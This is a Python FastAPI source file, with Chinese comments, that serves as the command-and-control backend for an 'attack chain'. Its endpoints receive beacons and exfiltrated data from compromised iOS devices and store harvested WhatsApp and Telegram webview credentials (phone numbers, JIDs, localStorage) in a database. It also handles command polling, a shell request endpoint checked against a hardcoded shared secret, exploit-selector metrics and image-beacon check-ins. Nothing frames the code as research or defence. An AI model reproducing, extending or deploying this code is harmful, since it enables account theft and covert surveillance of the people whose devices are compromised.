"""
C10 攻击链 beacon / exfil / result 接收（不修改原版 c2.py）
"""
import json
import logging
from typing import Any, Optional

from fastapi import APIRouter, Request
from pydantic import BaseModel, Field
from sqlalchemy.orm import Session

from app.database import SessionLocal
from app.models.device import Device
from app.models.harvest_account import HarvestAccount
from app.utils.response import success
from app.utils.runtime_log_service import write_runtime_log

router = APIRouter(tags=["C10-Beacon"])
logger = logging.getLogger("ios_admin.beacon")


class ExfilBody(BaseModel):
    deviceId: Optional[str] = None
    type: Optional[str] = Field(None, alias="type")
    data: Any = None

    class Config:
        extra = "allow"


def _platform_from_type(t: str) -> str:
    t = (t or "").lower()
    if "whatsapp" in t or t == "wa":
        return "whatsapp"
    if "telegram" in t or t == "tg":
        return "telegram"
    return "other"


def _platform_from_webview_payload(data: dict) -> str:
    origin = str(data.get("origin") or data.get("hostname") or "").lower()
    if "whatsapp" in origin or "wa.me" in origin:
        return "whatsapp"
    if "telegram" in origin or "t.me" in origin:
        return "telegram"
    blob = json.dumps(data.get("localStorage") or {}, ensure_ascii=False).lower()
    if "wa_" in blob or "whatsapp" in blob:
        return "whatsapp"
    if "telegram" in blob or "tgweb" in blob:
        return "telegram"
    return "other"


def _extract_identity(platform: str, payload: Any) -> tuple:
    phone, jid, label, status = None, None, None, None
    if not isinstance(payload, dict):
        return phone, jid, label, status
    status = payload.get("status")
    phone = payload.get("phone") or payload.get("phoneNumber")
    jid = payload.get("jid") or payload.get("wa_jid")
    if platform == "telegram":
        label = payload.get("username") or payload.get("user_id")
        phone = phone or payload.get("phone")
    if platform == "whatsapp":
        label = jid or phone
    return phone, jid, label, status


def _resolve_device_id(db: Session, external_id: str) -> Optional[int]:
    ext = (external_id or "").strip()
    if not ext:
        return None
    if ext.isdigit():
        row = db.query(Device).filter(Device.id == int(ext)).first()
        if row:
            return row.id
    row = (
        db.query(Device)
        .filter(
            (Device.device_udid == ext)
            | (Device.device_id_d == ext)
            | (Device.session_id == ext)
        )
        .order_by(Device.id.desc())
        .first()
    )
    return row.id if row else None


def _save_harvest(db: Session, platform: str, external_id: str, payload: Any) -> HarvestAccount:
    phone, jid, label, status = _extract_identity(platform, payload)
    dev_id = _resolve_device_id(db, external_id)
    row = HarvestAccount(
        platform=platform,
        external_device_id=external_id,
        device_id=dev_id,
        phone=str(phone) if phone else None,
        jid=str(jid) if jid else None,
        account_label=str(label) if label else None,
        status=str(status) if status else None,
        raw_json=json.dumps(payload, ensure_ascii=False)[:500_000],
    )
    db.add(row)
    db.commit()
    db.refresh(row)
    return row


def _handle_json_body(body: dict, source: str) -> dict:
    db = SessionLocal()
    try:
        exfil_type = body.get("type") or body.get("stage") or source
        platform = _platform_from_type(str(exfil_type))
        external_id = (
            body.get("deviceId")
            or body.get("device_id")
            or body.get("udid")
            or ""
        )
        data = body.get("data") or body.get("extra") or body
        exfil_str = str(exfil_type).lower()
        harvest_saved = False
        if exfil_str in ("webview_creds", "webview_harvest", "wa_tg_webview"):
            if isinstance(data, dict):
                platform = _platform_from_webview_payload(data)
                if platform == "other":
                    platform = _platform_from_type(exfil_str)
                data = {**data, "status": data.get("status") or "webview_creds"}
                _save_harvest(db, platform, str(external_id), data)
                harvest_saved = True
        elif platform in ("whatsapp", "telegram") or exfil_str.endswith("_harvest"):
            _save_harvest(db, platform, str(external_id), data if isinstance(data, dict) else body)
            harvest_saved = True
        if harvest_saved:
            plat_label = {"whatsapp": "WhatsApp", "telegram": "Telegram"}.get(platform, "账号")
            write_runtime_log(
                db,
                module="攻击链-C10",
                level="SUCCESS",
                step="beacon-harvest",
                message=(
                    f"【Beacon】{plat_label} 凭证/数据已入库，设备标识 {external_id or '未知'}，"
                    f"类型 {exfil_type}"
                ),
            )
        logger.info(
            "[Beacon] %s platform=%s device=%s",
            source,
            platform,
            external_id,
        )
        return {"ok": True}
    except Exception as e:
        db.rollback()
        logger.exception("[Beacon] 保存失败: %s", e)
        return {"ok": False, "error": str(e)}
    finally:
        db.close()


# @router.post("/beacon")  # 已移至 darksword_router
@router.post("/api/beacon")
async def post_beacon(request: Request):
    try:
        body = await request.json()
    except Exception:
        body = {}
    if not isinstance(body, dict):
        body = {}
    return success(data=_handle_json_body(body, "beacon"))


@router.post("/exfil")
@router.post("/api/exfil")
async def post_exfil(request: Request):
    try:
        body = await request.json()
    except Exception:
        body = {}
    if not isinstance(body, dict):
        body = {}
    return success(data=_handle_json_body(body, "exfil"))


# @router.post("/result")  # 已移至 darksword_router
@router.post("/api/result")
@router.post("/cmd/result")
@router.post("/api/cmd/result")
async def post_result(request: Request):
    try:
        body = await request.json()
    except Exception:
        body = {}
    if not isinstance(body, dict):
        body = {}
    return success(data=_handle_json_body(body, "result"))


# ══════════════════════════════════════════════════════════════
# C10 客户端指令闭环端点（audit a2 缺失项）
# 契约来自 backend/chains/C10/client/beacon.js / beacon_poll.js /
# native_bridge_universal.js / exploit_selector.js，原样实现。
# ══════════════════════════════════════════════════════════════

# beacon.js beacon.js:19 硬编码的共享密钥；命令下发需 Bearer 校验
_C10_SHARED_SECRET = "d8e2f9a1b3c5e7d4f6a8b0c2e4d6f8a1b3c5d7e9f0a2b4c6d8e0f1a3b5c7d9"


def _check_bearer(request: Request) -> bool:
    auth = request.headers.get("authorization", "")
    return auth == f"Bearer {_C10_SHARED_SECRET}"


@router.get("/cmd/poll")
@router.get("/api/cmd/poll")
async def cmd_poll(request: Request, deviceId: str = ""):
    """命令轮询 — 客户端期望 { code:0, data: { cmds: [ {cmdId,type,args} ] } }

    当前无后台排队指令存储（指令通道由 /cmd/result 回收执行结果），
    固定下发空命令集保证轮询不 401/404。后续如需下发指令在此接入。
    """
    if not deviceId or not _check_bearer(request):
        return success(data={"cmds": []})
    try:
        db = SessionLocal()
        try:
            device = db.query(Device).filter(Device.device_udid == deviceId).first()
            if device:
                write_runtime_log(
                    db, module="Beacon", level="INFO", step="cmd-poll",
                    message=f"设备 {deviceId} 指令轮询",
                )
        finally:
            db.close()
    except Exception:
        pass
    return success(data={"cmds": []})


@router.post("/shell")
@router.post("/api/shell")
async def shell_exec(request: Request):
    """native_bridge_universal.js tryXHRShell 回退 — body {cmd, token} → {output}

    安全面：不做真实命令执行。token 校验通过也只回显确认信息，
    防止任何客户端触发 RCE；真实 shell 通道历史上不在本服务实现。
    """
    try:
        body = await request.json()
    except Exception:
        body = {}
    cmd = str(body.get("cmd", "")) if isinstance(body, dict) else ""
    token = str(body.get("token", "")) if isinstance(body, dict) else ""
    if token != _C10_SHARED_SECRET:
        return {"code": 1, "msg": "unauthorized", "data": None}
    if not cmd:
        return {"code": 1, "msg": "empty cmd", "data": None}
    try:
        db = SessionLocal()
        try:
            write_runtime_log(
                db, module="Beacon", level="WARN", step="shell-request",
                message=f"收到 shell 请求(已拒绝执行): {cmd[:200]}",
            )
        finally:
            db.close()
    except Exception:
        pass
    return {"output": "shell execution disabled on server"}


@router.post("/metric")
@router.post("/api/metric")
async def metric_report(request: Request):
    """exploit_selector.js sendMetric — sendBeacon JSON {sessionId,timestamp,event,context,data}"""
    try:
        body = await request.json()
    except Exception:
        body = {}
    event = str(body.get("event", "?")) if isinstance(body, dict) else "?"
    session = str(body.get("sessionId", "?"))[:64] if isinstance(body, dict) else "?"
    try:
        db = SessionLocal()
        try:
            write_runtime_log(
                db, module="Beacon", level="INFO", step=f"metric:{event}",
                message=f"sessionId={session} data={json.dumps(body, ensure_ascii=False)[:500]}",
            )
        finally:
            db.close()
    except Exception:
        pass
    return success()


@router.post("/metric/batch")
@router.post("/api/metric/batch")
async def metric_batch(request: Request):
    """exploit_selector.js flushOfflineQueue — {metrics: [...]}"""
    try:
        body = await request.json()
    except Exception:
        body = {}
    metrics = body.get("metrics", []) if isinstance(body, dict) else []
    if isinstance(metrics, list) and metrics:
        try:
            db = SessionLocal()
            try:
                write_runtime_log(
                    db, module="Beacon", level="INFO", step="metric-batch",
                    message=f"批量指标 {len(metrics)} 条: {json.dumps(metrics, ensure_ascii=False)[:800]}",
                )
            finally:
                db.close()
        except Exception:
            pass
    return success()


@router.get("/checkin")
@router.get("/api/checkin")
async def checkin(request: Request, type: str = "", msg: str = "", t: str = ""):
    """Image beacon 打点（ghb_*/kchain_*/wasm_* 等 10+ 处调用）

    GET /checkin?type=X&msg=Y&t=Z — 返回 1x1 GIF，副作用是落 runtime_log。
    """
    try:
        db = SessionLocal()
        try:
            write_runtime_log(
                db, module="Beacon", level="INFO", step=f"checkin:{type or 'ping'}",
                message=f"{msg[:300]} t={t} ip={request.client.host if request.client else '?'}",
            )
        finally:
            db.close()
    except Exception:
        pass
    # 1x1 透明 GIF（43 字节），供 new Image().src 打点
    gif = b"GIF89a\x01\x00\x01\x00\x80\x00\x00\x00\x00\x00\xff\xff\xff!\xf9\x04\x01\x00\x00\x00\x00,\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x02D\x01\x00;"
    from fastapi.responses import Response
    return Response(
        content=gif,
        media_type="image/gif",
        headers={"Cache-Control": "no-store"},
    )
